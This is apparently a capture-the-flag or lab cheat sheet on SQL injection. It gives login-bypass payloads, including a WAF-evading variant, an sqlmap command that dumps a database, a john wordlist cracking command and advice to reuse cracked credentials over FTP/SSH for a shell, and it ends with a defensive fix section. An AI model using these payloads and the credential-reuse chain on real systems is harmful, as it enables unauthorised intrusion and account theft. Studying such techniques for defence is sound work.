# SQL Injection

~2 boxes: one login **auth-bypass** (also past a WAF), one unauthenticated
**data-extraction** that leaked hashes to crack offline and reuse.

## Auth bypass

```sql
' OR '1'='1'-- -
admin'-- -
' || '1'='1        -- logical-operator variant that slipped past the WAF
```

A WAF is a speed bump — alternate operators, case/encoding, and logic variants get a
working payload through — the variant list lives in
[PayloadsAllTheThings — SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection).
Recovered values were Base64 — decode after extraction.

## Extraction → reuse

```bash
sqlmap -u "http://$TARGET/page?id=1" --batch --dump      # when manual is slow
```

The value is usually *indirect*: dump users → crack offline → **reuse** across FTP/SSH to
land a shell.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

## Root cause & fix

User input concatenated into SQL; compounded by crackable hashes and credential reuse.

**Fix (blue team):** parameterised queries / prepared statements everywhere — the real fix;
least-privilege DB account; strong salted hashing; WAF and input validation only as extra
layers.
